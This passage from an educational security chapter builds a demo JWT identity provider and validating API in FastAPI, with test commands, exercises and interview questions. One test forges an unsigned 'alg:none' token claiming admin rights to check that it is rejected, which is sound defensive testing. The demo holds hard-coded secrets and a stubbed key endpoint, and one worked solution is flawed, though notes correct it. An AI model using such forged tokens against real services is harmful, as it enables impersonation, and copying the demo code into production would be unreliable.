*Note:* in FastAPI, plain function parameters such as `grant_type` are read from the *query string*, not from a form body; to accept the `-d "grant_type=..."` form that the test commands send, they would need to be declared with `Form(...)`. The JWKS function is also a stub (missing `n` and `e`), so the API server in this demo cannot truly verify signatures until those are filled in, as the comments say. `datetime.utcnow()` is deprecated in newer Python versions. The hard-coded client secrets are for illustration only.

</details>

```python
# auth_server.py — simplified IdP for demonstration
from fastapi import FastAPI, HTTPException
from jose import jwt
from datetime import datetime, timedelta
import secrets, json

app = FastAPI()

# In production: load from Vault, not hardcoded!
PRIVATE_KEY = open("private_key.pem").read()
KEY_ID = "key-2024-01"

@app.post("/oauth/token")
async def issue_token(grant_type: str, client_id: str, client_secret: str):
    """Client Credentials flow for service-to-service auth."""
    # Verify client credentials (from Vault in production)
    valid_clients = {
        "products-service": "secret-abc123",
        "orders-service": "secret-def456",
    }
    if valid_clients.get(client_id) != client_secret:
        raise HTTPException(401, "Invalid client credentials")
    
    now = datetime.utcnow()
    claims = {
        "sub": client_id,
        "iss": "https://auth.example.com",
        "aud": "api.example.com",
        "iat": now,
        "exp": now + timedelta(hours=1),
        "jti": secrets.token_hex(16),    # Unique token ID
        "roles": ["service"],
        "client_id": client_id,
    }
    
    token = jwt.encode(
        claims,
        PRIVATE_KEY,
        algorithm="RS256",
        headers={"kid": KEY_ID},
    )
    
    return {
        "access_token": token,
        "token_type": "Bearer",
        "expires_in": 3600,
    }

@app.get("/.well-known/jwks.json")
async def jwks():
    """Public key endpoint for JWT verification."""
    # Return public key in JWKS format
    # In production: generated from actual RSA key parameters
    return {
        "keys": [{
            "kty": "RSA",
            "use": "sig",
            "alg": "RS256",
            "kid": KEY_ID,
            # n, e parameters: RSA public key components (base64url encoded)
            # Generated from the actual private key
        }]
    }
```

### API Service with JWT Validation

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**API service** — A program that offers endpoints (`/api/products`) to others and checks that callers are allowed. *(API explained fully in "Prerequisites" above)*

**`HTTPBearer` and `Security`** — FastAPI helpers that read the `Authorization: Bearer <token>` header from each request and give your code the token as `credentials.credentials`.

**`Depends(validate_token)` (dependency)** — A FastAPI feature: before running a route, FastAPI runs `validate_token` and passes its result in. If validation raises an error, the route never runs. This is how every endpoint is protected without repeating code.

**Constants** — `JWKS_URI`, `AUDIENCE`, `ISSUER`, `ALLOWED_ALGORITHMS` are configuration values written in capitals by convention. `http://auth-server:8001/...` is the address of the identity provider (`auth-server` is a hostname; use `localhost` when running everything on one machine).

**`_jwks_cache = {}` / `global`** — A module-level dictionary remembering the downloaded keys. The `global` keyword lets a function change those variables rather than creating local copies.

**Rate-limited refresh** — If the key list was fetched less than 300 seconds ago and the `kid` is unknown, reject rather than download again. Prevents a flood of unknown `kid`s from hammering the identity provider.

**`async with httpx.AsyncClient() as client: resp = await client.get(JWKS_URI, timeout=5.0)`** — Download the key list over the network without blocking, giving up after 5 seconds. `resp.raise_for_status()` raises an error for failure responses; `resp.json()["keys"]` extracts the list.

**`{k["kid"]: k for k in keys}`** — Dictionary comprehension: build a lookup table from `kid` to key.

**`validate_token`** — Takes the credentials, reads the unverified header (only to get `alg` and `kid`), enforces the algorithm allowlist (Step 1), fetches the public key (Step 2), then calls `jwt.decode(...)` with the allowlist, audience and issuer so that signature, expiry, audience and issuer are all checked. Returns the claims or raises `HTTPException(401, ...)`. *(five checks explained fully in "The Five Critical JWT Validation Steps" above)*

**`except JWTError as e`** — Catches any JWT problem and turns it into a 401 response.

**Route functions** — `@app.get("/api/products")` handles GET requests for the product list; `@app.get("/api/products/{product_id}")` includes a *path parameter*: the `{product_id}` portion of the address becomes the argument, converted to a whole number (`int`). `claims: dict = Depends(validate_token)` gets the checked claims.

**`"products": [...]`** — The `...` is a placeholder for the real data.

**Authorization check** — `if "service" not in claims.get("roles", []): raise HTTPException(403, ...)`. `.get("roles", [])` returns the roles or an empty list; `not in` tests absence; 403 means "known, but not permitted". Note the difference: authentication (valid token) first, then authorization (this check).

*Note:* a missing `kid` becomes the empty string, which then simply fails to be found. In `get_public_key`, if the cache is empty the code skips the cooldown (that is the `and _jwks_cache` part), so the first request always triggers a download.

</details>

```python
# api_server.py
from fastapi import FastAPI, Depends, HTTPException, Security
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from jose import jwt, JWTError
import httpx, time

app = FastAPI()
security = HTTPBearer()

JWKS_URI = "http://auth-server:8001/.well-known/jwks.json"
AUDIENCE = "api.example.com"
ISSUER = "https://auth.example.com"
ALLOWED_ALGORITHMS = ["RS256"]

# JWKS cache
_jwks_cache = {}
_jwks_fetched_at = 0

async def get_public_key(kid: str) -> dict:
    global _jwks_cache, _jwks_fetched_at
    
    if kid in _jwks_cache:
        return _jwks_cache[kid]
    
    # Rate-limit JWKS refreshes
    if time.time() - _jwks_fetched_at < 300 and _jwks_cache:
        raise HTTPException(401, f"Unknown key ID: {kid}")
    
    async with httpx.AsyncClient() as client:
        resp = await client.get(JWKS_URI, timeout=5.0)
        resp.raise_for_status()
        keys = resp.json()["keys"]
    
    _jwks_cache = {k["kid"]: k for k in keys}
    _jwks_fetched_at = time.time()
    
    if kid not in _jwks_cache:
        raise HTTPException(401, f"Key ID {kid} not in JWKS")
    return _jwks_cache[kid]

async def validate_token(
    credentials: HTTPAuthorizationCredentials = Security(security)
) -> dict:
    token = credentials.credentials
    
    try:
        # Decode header WITHOUT verifying (just to get kid)
        header = jwt.get_unverified_header(token)
    except JWTError:
        raise HTTPException(401, "Malformed token")
    
    # Step 1: Algorithm restriction
    if header.get("alg") not in ALLOWED_ALGORITHMS:
        raise HTTPException(401, f"Algorithm {header.get('alg')} not allowed")
    
    # Step 2: Get public key
    public_key = await get_public_key(header.get("kid", ""))
    
    try:
        # Steps 2-5: Signature + expiry + audience + issuer
        claims = jwt.decode(
            token,
            public_key,
            algorithms=ALLOWED_ALGORITHMS,
            audience=AUDIENCE,
            issuer=ISSUER,
        )
    except JWTError as e:
        raise HTTPException(401, f"Token invalid: {e}")
    
    return claims

@app.get("/api/products")
async def list_products(claims: dict = Depends(validate_token)):
    return {
        "products": [...],
        "served_to": claims["sub"],
    }

@app.get("/api/products/{product_id}")
async def get_product(product_id: int, claims: dict = Depends(validate_token)):
    # Authorization: check claims["roles"] contains "service" or user role
    if "service" not in claims.get("roles", []):
        raise HTTPException(403, "Insufficient permissions")
    return {"id": product_id, "name": "Widget"}
```

### Testing the Full Flow

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**End-to-end test** — Running the whole system together (issuer, token, API) to see it work as a user would.

**`uvicorn auth_server:app --port 8001 &`** — `uvicorn` runs a FastAPI app. `auth_server:app` means "in the file `auth_server.py`, use the object named `app`". `--port 8001` picks the numbered door on the machine to listen on. The trailing `&` runs it in the background so the terminal stays free.

**`curl`** — A command-line tool for sending HTTP requests. Flags used: `-s` (silent: hide progress output), `-X POST` (use the POST method), `-d "..."` (send this as the request body data), `-H "..."` (add a header). `\` at a line end continues the command.

**`TOKEN=$(...)`** — Run the command inside `$( )` and store its output in a shell variable called `TOKEN`. The pipe `|` hands one command's output to the next: here curl's JSON reply is passed to a short Python program.

**`python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])"`** — `-c` runs the quoted Python code. It reads the JSON from standard input (`sys.stdin`), parses it with `json.load`, and prints the `access_token` field.

**`echo "Token: ${TOKEN:0:50}..."`** — `echo` prints text. `${TOKEN:0:50}` means "the first 50 characters of the variable", so we do not print the whole long token.

**`curl -H "Authorization: Bearer $TOKEN" http://localhost:8002/api/products`** — Call the API presenting the token. `localhost` means "this same computer"; `8002` is the API server's port. `$TOKEN` inserts the variable's value.

**Algorithm confusion test (`alg:none`)** — Hand-build a forged token to prove the validator rejects it:
- `EVIL_HEADER=$(echo '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')` — write the header JSON, convert to Base64 (`base64`; `-w0` = no line wrapping), then use `tr` (translate characters) to swap `+` and `/` for `-` and `_` (URL-safe) and delete the `=` padding.
- `EVIL_PAYLOAD` — the same for a payload claiming to be an `attacker` with `roles: ["admin"]` and a far-future expiry (`9999999999` as a Unix timestamp is the year 2286).
- `EVIL_TOKEN="${EVIL_HEADER}.${EVIL_PAYLOAD}."` — join with dots; the empty part after the last dot is the missing signature.
- The API is expected to answer `401 {"detail":"Algorithm none not allowed"}`.

**HTTP 401** — "Unauthorized": the server could not authenticate you.

**`#` comments** — Notes, not commands.

*Note:* `base64 -w0` is a GNU/Linux option; macOS's `base64` has no `-w` flag (it does not wrap by default), and `echo` appends a newline that gets encoded too. On macOS use `printf '%s' '...' | base64 | tr ...` instead. Also, with the demo's incomplete JWKS endpoint the "valid token" call will not fully succeed until the RSA `n` and `e` values are added.

</details>

```bash
# Start both servers
uvicorn auth_server:app --port 8001 &
uvicorn api_server:app --port 8002 &

# Get a token
TOKEN=$(curl -s -X POST http://localhost:8001/oauth/token \
  -d "grant_type=client_credentials&client_id=products-service&client_secret=secret-abc123" \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

echo "Token: ${TOKEN:0:50}..."

# Call API with token
curl -H "Authorization: Bearer $TOKEN" http://localhost:8002/api/products

# Test: algorithm confusion attack
# Craft a token with alg:none
EVIL_HEADER=$(echo '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
EVIL_PAYLOAD=$(echo '{"sub":"attacker","roles":["admin"],"aud":"api.example.com","iss":"https://auth.example.com","exp":9999999999}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
EVIL_TOKEN="${EVIL_HEADER}.${EVIL_PAYLOAD}."

curl -H "Authorization: Bearer $EVIL_TOKEN" http://localhost:8002/api/products
# Expected: 401 {"detail":"Algorithm none not allowed"}
```

---

## Exercises

### Conceptual Exercises

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Conceptual exercise** — A question about ideas and reasoning, answered in words and diagrams rather than by running code.

**OAuth2 grant type selection (Ex. 1)** — Choose the right recipe for each situation. Hints: *(a) a user logging into a web app* has a human and a browser, so Authorization Code + PKCE. *(b) a cron job syncing two services* has no human, so Client Credentials. *(c) a smart TV app* has awkward input, so Device Flow. *(d) a CLI tool deploying infrastructure for a developer* has a human but no easy browser inside the tool, so Device Flow (or Authorization Code with a local browser redirect). *(all explained fully in "1. OAuth2 Flows: Choosing the Right One" above)* **Smart TV app** — an application that runs on a television; **music library** — the user's stored songs; **infrastructure** — the servers, networks and cloud resources a company runs, which a *deployment tool* creates or changes.

**JWT library `jwt.decode(token, key)` without `algorithms` (Ex. 2)** — The two attack classes: `alg:none` (unsigned tokens accepted) and RS256-to-HS256 confusion (public key used as an HMAC secret). *(explained fully in "JWT Attack Vulnerabilities" above)* The fix is to pass `algorithms=["RS256"]`.

**RBAC hierarchy design (Ex. 3)** — Roles may inherit from others (a *hierarchy*): e.g. `superadmin` includes `tenant admin`'s rights. Terms:
- *Tenant admin* — manages users within one customer organisation.
- *Superadmin* — manages every tenant; the most powerful.
- *Read-only auditor* — can view activity logs but change nothing.
- *Support staff* — can view, but not modify, any tenant's data.
- *Elevate (privilege escalation)* — a lower-level user gaining higher rights. Prevent by: only superadmins can grant admin roles, role grants are checked server-side, scoping roles to a tenant, and logging every grant.
*(multi-tenant and RBAC explained fully in "3. Role-Based Access Control (RBAC) at Scale" above)*

**Zero-trust versus perimeter (Ex. 4)** — Compare how four kinds of access are treated: *internal servers*, *laptops on the corporate VPN*, *third-party contractors with VPN access*, and *cloud services in the company's VPC* (virtual private cloud, a private network inside a cloud provider). Under the perimeter model all are trusted once inside; under zero-trust every request is verified by identity, device and context. *(explained fully in "5. Zero-Trust Network Architecture (BeyondCorp Model)" above)* **Trust level** — how much access the model automatically grants.

**Secret rotation design (Ex. 5)** — Replacing a password shared by five services with *no downtime*. A usual approach is the *dual-credential overlap*: create the new password while the old one still works, update each service, then revoke the old one. The **risk window** is the time during which both are valid or some services lag. Vault's dynamic credentials avoid it: each service instance has its own temporary password, so nothing is shared and nothing has to be rotated by hand. *(explained fully in "Dynamic Secrets: Database Credentials" above)*

**Downtime** — A period when the service is unavailable.

</details>

1. **OAuth2 flow selection:** For each scenario, identify the correct OAuth2 grant type: (a) a user logging into a web app, (b) a cron job that syncs data between two services, (c) a smart TV app that needs to access user's music library, (d) a CLI tool that deploys infrastructure on behalf of a developer.

2. **JWT attack analysis:** You are reviewing a JWT library's code. It calls `jwt.decode(token, key)` without specifying `algorithms`. What are the two attack classes this enables? Write the corrected call.

3. **RBAC hierarchy design:** A multi-tenant B2B SaaS needs: tenant admins who can manage their own users, superadmins who can manage all tenants, read-only auditors who can view all activity logs, and support staff who can view (but not modify) any tenant's data. Design the roles, permissions, and hierarchy. How do you ensure a tenant admin cannot elevate to superadmin?

4. **Zero-trust vs perimeter:** A company's network has: (a) internal servers, (b) employees' laptops on corporate VPN, (c) third-party contractors with VPN access, (d) cloud services in the company's VPC. Under the perimeter model, what trust level does each have? Under zero-trust, what changes and what remains the same?

5. **Secret rotation design:** A PostgreSQL password is shared across 5 microservices. Design a rotation procedure that: (a) creates a new password, (b) updates all 5 services without downtime, (c) revokes the old password. What is the sequence? What is the risk window? How does Vault dynamic credentials eliminate this problem entirely?

### Architecture Exercises

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Architecture exercise** — A design question: you draw components and justify choices. There is no single right answer; reasoning and trade-offs are what matter.

**Multi-tenant authorization (Ex. 1)** — A SaaS platform (software sold as a subscription service) with enterprises (tenants), each having departments. Roles: *department manager* (manages users in one department), *company admin* (all departments of one company), *platform admin* (all companies). Design: the *data schema* (database tables), *API enforcement* (where checks run), *caching strategy*, and the *cascade effect*: when a user's role changes, all dependent data (cached permissions, tokens, lower-level grants) must be updated consistently. *(explained fully in "3. Role-Based Access Control (RBAC) at Scale" above)*

**Zero-trust for microservices (Ex. 2)** — Design the whole security setup for a 20-service e-commerce platform on Kubernetes:
- *Service identity — what issues certificates?* A certificate authority such as SPIRE, Vault PKI or the service mesh's built-in CA. *(explained fully in "Implementing Zero-Trust in Microservices" and "Vault PKI: Dynamic TLS Certificates" above)*
- *Service-to-service authentication — which protocol?* mTLS.
- *Authorization policy — which tool?* OPA, Istio AuthorizationPolicy, or both.
- *Secret distribution — how does each service get database credentials?* Vault dynamic credentials via Kubernetes auth.
- *Audit logging — which events, stored where?* Authentication, authorization denials, secret reads and admin actions, in a write-once store. *(explained fully in "Principal Engineer Perspective" above)*

**E-commerce platform** — An online shop's whole backend.

**Incident response design (Ex. 3)** — *Incident response* is the planned way a team reacts to a security event. *Automated* means software does the first steps without waiting for a human. The trigger is more than 50 failed authentication attempts in five minutes (a possible *credential stuffing* or *brute-force* attack: trying many passwords). Actions: revoke all active sessions, force a password reset at next login, alert the security team with a timeline, and write to an *immutable audit store*. Components involved would include: the identity provider, a rate-limit or failure counter (often in Redis), a session store or token blocklist, an *event bus* or message queue (a channel that carries notifications between programs), an alerting or paging system, and write-once log storage.

**Timeline** — An ordered list of events with times, helpful for investigation.

</details>

1. **Multi-tenant authorization:** A SaaS platform has enterprises (tenants) each with departments. A "department manager" can manage users within their department. A "company admin" manages all departments in their company. A "platform admin" manages all companies. Design the full authorization model: data schema, API enforcement, caching strategy, and the cascade effect of changing a user's role.

2. **Zero-trust for microservices:** Design the complete zero-trust architecture for a 20-service e-commerce platform on Kubernetes. Include: service identity (what issues certificates?), service-to-service authentication (what protocol?), authorization policy (what tool enforces it?), secret distribution (how does each service get its database credentials?), and audit logging (what events and where stored?).

3. **Incident response design:** Design an automated incident response for a suspected credential compromise. Trigger: >50 failed auth attempts from a user in 5 minutes. Actions: (1) immediately revoke all active sessions, (2) require password reset on next login, (3) send alert to security team with timeline, (4) log to immutable audit store. What infrastructure components are involved?

### Quantitative Exercises

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Quantitative exercise** — A problem answered with numbers and a calculation.

**Token expiry** — The lifetime of an access token. Here 60 minutes.

**MTTR (here, mean time to revoke)** — An *average* (mean) time it takes the team to cancel access after a compromise is detected. Here 15 minutes. (In general engineering MTTR usually means "mean time to repair/recover"; this chapter reuses the letters for "revoke".)

**Expected value / "expected window"** — The long-run average of an uncertain quantity. If a token is stolen at a random moment, how long on average could the thief use it? Averaging over all possible theft times gives the expected window.

**Random point in the validity period** — Equal chance of any moment between 0 and 60 minutes; the average remaining life is the half-way point.

**JWKS cache performance** — Time spent downloading the identity provider's keys. *(JWKS explained fully in "The Five Critical JWT Validation Steps" above)*

**RPS (requests per second)** — Requests handled each second. `50,000 RPS` is fifty thousand per second.

**Latency numbers (1.5 ms vs 150 ms)** — A *millisecond (ms)* is one thousandth of a second. 1.5 ms per request when keys are cached; 150 ms on a *cache miss* (the key list must be fetched). *(explained fully in "JWT Validation Overhead" above)*

**Key rotation every 24 hours** — The identity provider switches to a new signing key daily, so instances must eventually load the new public key.

**Cache TTL of 5 minutes** — Cached keys are discarded after 300 seconds and re-fetched. The question: how many fetches per instance per day? A *service instance* is one running copy of the program; large systems run many copies.

**Fraction of requests** — A ratio (for example 1 in 4.32 billion), often written as a percentage.

</details>

1. **Token expiry risk calculation:** Access tokens expire in 60 minutes. Your MTTR (mean time to revoke) after detecting a compromise is 15 minutes. An attacker steals a token at a random time within the token's validity period. What is the expected window of unauthorized access? What token expiry would reduce this to <5 minutes expected unauthorized access?

2. **JWKS cache performance:** Your service handles 50,000 RPS. JWT validation takes 1.5ms per request when the JWKS is cached (in-memory). JWKS cache miss (network fetch) takes 150ms. Your IdP rotates keys every 24 hours. Cache TTL is 5 minutes. How many JWKS refreshes occur per service instance per day? What fraction of requests experience cache miss latency?

### Solutions to Quantitative Exercises

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Solution** — The worked answer. Read it with a pencil: each line is one reasoning step.

**Exercise 1 symbols** — `60/2 = 30` is "average remaining life is half of 60 minutes". `<` means "less than"; `expiry/2` is the average remaining life; `MTTR` is the revoke delay. `(expiry/2) - MTTR < 5` says "average exposure after revocation is under 5 minutes". `→` means "which gives".

**Bold numbers (`15 minutes`)** — Final answers.

**The reasoning in plain words** — A stolen token has on average 30 minutes left. If it takes 15 minutes to cancel access, the thief gets about 15 minutes. To get under 5 minutes the solution suggests choosing an expiry of 15 minutes so the token usually expires before revocation finishes.

**Exercise 2 arithmetic** — One key rotation per day means one forced refresh per instance per day. There are 24 × 60 × 60 = 86,400 seconds per day; at 50,000 requests per second that is 50,000 × 86,400 = 4,320,000,000 (4.32 billion) requests per day. One slow request in 4.32 billion is effectively 0%. **Cold cache** means the cache is empty after a restart, so the first request is slow (150 ms), which is negligible. **Autoscaling fleets** are groups of instances that a platform adds or removes automatically with demand.

*Note:* the Exercise 1 analysis is a simplification. A cleaner model: if the theft time is uniform over a token's 60-minute life, the thief's remaining time is uniform between 0 and 60 minutes, and the thief loses access at whichever comes first, token expiry or revocation 15 minutes after the theft. The expected exposure is then 15 − 15²/(2×60) ≈ 13.1 minutes. A 15-minute token gives about 7.5 minutes on average (its remaining life is uniform between 0 and 15), so getting the average under 5 minutes needs an expiry of roughly 10 minutes or less. Also, ordinary JWTs cannot be revoked at all without a blocklist, so the practical limit is the expiry time.

*Note:* Exercise 2 assumes keys are only re-fetched on rotation. But the problem states a 5-minute cache TTL, which would mean one refresh every 5 minutes: 24 × 12 = 288 refreshes per instance per day (still a negligible fraction of 4.32 billion requests per day). The chapter's own sample code only refreshes on an unknown `kid`, which matches the solution's "1 per day".

</details>

**Exercise 1 — Token expiry risk:**
- Token valid for 60 minutes. Attacker steals at random point in 60-minute window.
- Average time remaining on stolen token: 60/2 = 30 minutes.
- MTTR after detection: 15 minutes. But: detection may take time too.
- Expected unauthorized access window: 30 minutes (if immediate detection) up to 60 minutes (if detected just as token expires).
- Assuming detection at MTTR (15 min after theft): stolen token has 30 min expected remaining - 15 min MTTR = **15 minutes expected unauthorized access**.
- For <5 minutes expected unauthorized access with 15-minute MTTR:
  Need: (expiry/2) - MTTR < 5 → expiry/2 < 20 → expiry < 40 minutes.
  But to be safe: expiry = **15 minutes** (stolen token at midpoint = 7.5 min remaining; MTTR=15 min means token expired before revocation — zero access window).

**Exercise 2 — JWKS cache performance:**
- Key rotations per day: 1 rotation / 24 hours = 1 rotation.
- Cache TTL: 5 minutes. After rotation: all in-memory caches have old key.
- Cache miss on first request after key rotation: at most `num_instances` cache misses, over 5-minute TTL window = **1 JWKS refresh per instance per key rotation** = 1 refresh per 24 hours per instance.
- Additional refreshes: for unknown `kid` (won't happen if only 1 key). Total: **1 refresh/day per instance**.
- Fraction of requests with cache-miss latency: 1 refresh per 86,400 seconds. At 50,000 RPS, total requests per day = 4.32 billion. Cache miss requests = **effectively 0% (1 in 4.32 billion)**.
- Practical concern: on service restart (cold cache). First request = 150ms. Negligible for autoscaling fleets.

---

## Interview Questions

### Beginner Level

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Interview question** — A question asked by an employer to test knowledge. These are grouped by seniority level: beginner, senior, staff, principal. Every level expects you to know the levels below it.

**Authentication vs authorization (Q1)** — Authentication proves *who you are*; authorization decides *what you may do*. *(explained fully in the chapter title block at the top)*

**JWT and its three parts (Q2)** — A signed token made of header, payload and signature, written as three Base64URL pieces separated by dots. *(explained fully in "2. JWT: Structure, Validation, and Vulnerabilities" above)*

**OAuth2 and Client Credentials (Q3)** — OAuth2 is the standard for getting limited-access tokens without sharing passwords. Use Client Credentials when one program (no human) calls another, like a nightly batch job calling an API. *(explained fully in "Client Credentials (Service-to-Service)" above)*

**Principle of least privilege (Q4)** — Give every person and program the smallest set of permissions needed for their job, so that when something goes wrong the damage is limited. *Analogy:* a hotel housekeeper's key opens guest rooms but not the manager's office. It matters because every extra permission is extra damage if the account is stolen (see "Scenario 2: Overly Permissive IAM Role — Privilege Escalation" above).

**Secret (Q5)** — A value that must stay hidden (password, API key, private key). It should not be in source code because source code is copied widely and its history is permanent, so the secret is exposed to everyone who can read the code, forever. Use a secrets manager instead. *(explained fully in "6. Secrets Management with HashiCorp Vault" above)*

</details>

1. What is the difference between authentication and authorization?
2. What is a JWT and what three parts does it contain?
3. What is OAuth2 used for? When would you use the Client Credentials flow?
4. What is the principle of least privilege and why does it matter?
5. What is a secret and why should it not be stored in source code?

### Senior Level

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Senior engineer** — An experienced engineer expected to design features independently, not just implement tickets.

**Authorization Code + PKCE and what PKCE prevents (Q1)** — Login recipe for apps with humans; PKCE stops a stolen authorization code from being exchanged for tokens by an attacker. *(explained fully in "Visual Explanation: OAuth2 Authorization Code Flow" above)*

**Five validation steps; skipping audience validation (Q2)** — Without the audience check, a token meant for one service works on another (the *confused deputy* problem). *(explained fully in "The Five Critical JWT Validation Steps" and "JWT Attack Vulnerabilities" above)*

**Session management system (Q3)** — Designing how a website remembers a logged-in user. Choices: *token types* (short-lived access tokens plus refresh tokens, or session cookies), *storage mechanism* (where the browser keeps it: an **HttpOnly, Secure cookie** that scripts cannot read, versus *localStorage*, a browser storage area that any script on the page can read and so is more exposed to *XSS*, cross-site scripting, where injected scripts steal data), and *revocation* (cancelling sessions: server-side session store, token blocklist, short lifetimes). *(cookies and revocation explained fully in "Authentication Mechanism Comparison" and "Token Size Impact" above)*

**Static password in environment variable vs Vault dynamic credentials (Q4)** — The environment variable is simple but a standing risk; Vault's temporary credentials limit damage, at the cost of running Vault and handling renewal. *(explained fully in "Dynamic Secrets: Database Credentials" above)* **Operational cost** — the ongoing work of running and maintaining something.

**mTLS and what it proves that a JWT cannot (Q5)** — mTLS proves, at the connection level, that the other end holds a private key matching a trusted certificate. A JWT is a bearer token: whoever holds the text can use it, so a stolen JWT works from anywhere, whereas an mTLS identity can only be used by the holder of the private key. They are often used together: mTLS for the connection, JWT for end-user identity. *(mTLS and bearer explained fully in "Prerequisites" and "Client Credentials (Service-to-Service)" above)*

</details>

1. Explain the Authorization Code + PKCE flow. What attack does PKCE prevent?
2. Describe the five critical JWT validation steps. What happens if you skip audience validation?
3. Design a session management system for a web application: what token types, what storage mechanism, how do you handle revocation?
4. A service needs to connect to PostgreSQL. Compare: (a) static password in environment variable, (b) Vault dynamic credentials. What is the security improvement and operational cost of each?
5. Explain mTLS for service-to-service authentication. What does it prove that a JWT cannot?

### Staff Level

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Staff engineer** — A senior-plus role: someone who leads designs spanning several teams and sets technical direction.

**RBAC system for 10,000 tenants at 100K RPS (Q1)** — Design a role system for ten thousand customer organisations handling one hundred thousand requests per second. Cover the *data model* (tables), *caching strategy* (Redis), *invalidation* (clearing cached permissions after a change) and *performance* (latency and throughput under load). *(each explained fully in "RBAC Data Model" and "Caching RBAC Decisions" above)* **K** means a thousand, so 100K = 100,000.

**Implement JWT validation in any language (Q2)** — Write the five checks yourself, explaining what each prevents. *(explained fully in "The Five Critical JWT Validation Steps" above)*

**BeyondCorp vs VPN (Q3)** — A VPN puts a remote machine *inside* the trusted network; BeyondCorp trusts no network and checks each request for identity, device and context. **Production database access for an engineer** — design the login path: strong login with MFA, a managed device, a short-lived credential, access via a proxy, and logging of every session. *(explained fully in "5. Zero-Trust Network Architecture (BeyondCorp Model)" above)*

**Three of twenty microservices sharing the same IAM role (Q4)** — The risk: compromise of any one grants all three's access; permissions can never be tightened for one without affecting the others. Remediate without downtime: create separate roles, grant each only what it uses, switch services one at a time (e.g. by rolling deployment, replacing instances gradually), then remove the shared role. *(IAM explained fully in "Scenario 2: Overly Permissive IAM Role — Privilege Escalation" above)* **Security audit** — an independent review of a system's security.

</details>

1. Design the complete RBAC system for a multi-tenant SaaS with 10,000 tenants. Include: data model, caching strategy, invalidation, and performance under 100K RPS.
2. Implement JWT validation in a language of your choice, demonstrating all five validation steps. Explain the attack prevented by each step.
3. Explain zero-trust networking. How does BeyondCorp differ from VPN-based access? Design the authentication architecture for an engineer accessing a production database.
4. A security audit finds that 3 of your 20 microservices share the same AWS IAM role. What is the risk? How do you remediate without service downtime?

### Principal Level

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Principal engineer** — One of the most senior engineering roles: sets company-wide technical strategy and is expected to reason about risk, cost and people as well as code.

**Healthcare SaaS and HIPAA (Q1)** — *HIPAA* is the US law protecting patients' health information (called *PHI*, protected health information). A *SaaS* platform is software offered as a subscription. Controls to design: *data access* (who may see what), *audit logging*, *session management*, *encryption* (at rest and in transit), and *third-party integrations* (other companies' systems that connect; they need contracts called *Business Associate Agreements*).

**Analyze the Okta 2023 breach (Q2)** — Say what controls would have *prevented* the initial compromise, *limited the blast radius*, and *enabled faster detection*. *(explained fully in "Okta 2023 Breach: How Contained Blast Radius Prevents Catastrophe" above)*

**Supply chain security program for 500 engineers, 10,000 enterprise customers (Q3)** — Include *SBOM generation and distribution* (building the ingredient list and sharing it with customers), *container image signing* (Sigstore), *dependency vulnerability management* (finding and updating flawed libraries) and *breach notification procedures* (the plan and legal duty to tell customers quickly). *(explained fully in "7. Supply Chain Security: SLSA, SBOM, and Sigstore" above)* **Enterprise customers** — large organisations buying the product.

**RBAC vs ABAC vs ReBAC (Q4)** — *RBAC*: by role. *ABAC*: by attributes. *ReBAC (Relationship-Based Access Control)*: by relationships in a graph: "Alice may view this post because she is a friend of its author" or "Bob can moderate this group because he is a member of it with the moderator role". *(RBAC and ABAC explained fully in "3. Role-Based Access Control (RBAC) at Scale" and "Attribute-Based Access Control (ABAC)" above)* **Social network** — a service where users connect with and share content with each other. **Friends-of-friends** — people two connections away. **Flagged, hidden, removed** — moderation states of content. Systems like Google's Zanzibar (a global authorization system) popularised ReBAC at scale: it stores relationships as tuples and answers "can X do Y to Z?" by following them.

</details>

1. Design the security architecture for a healthcare SaaS platform (HIPAA compliance). What specific controls are required for: data access, audit logging, session management, encryption, and third-party integrations?
2. Analyze the Okta 2023 breach. What architectural controls would have: (a) prevented the initial compromise, (b) limited the blast radius after compromise, (c) enabled faster detection?
3. Design a supply chain security program for a 500-engineer company shipping to 10,000 enterprise customers. Include: SBOM generation and distribution, container image signing, dependency vulnerability management, and breach notification procedures.
4. Compare RBAC, ABAC, and ReBAC (relationship-based access control) for a social network where: users can share posts with specific friends, friends-of-friends, or the public; groups have admins, members, and moderators; content can be flagged, hidden, or removed by different roles. Which model is correct and how would you implement it at scale?

---

## Summary

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Summary** — A short recap of the whole chapter. Every term here has been explained above; this block gives a compact version.

**Three pillars: authentication, authorization, transport security** — Prove who you are; decide what you may do; protect the channel the data travels on. Zero-trust applies all three to every request regardless of network location. *(explained fully in "Mental Model" above)*

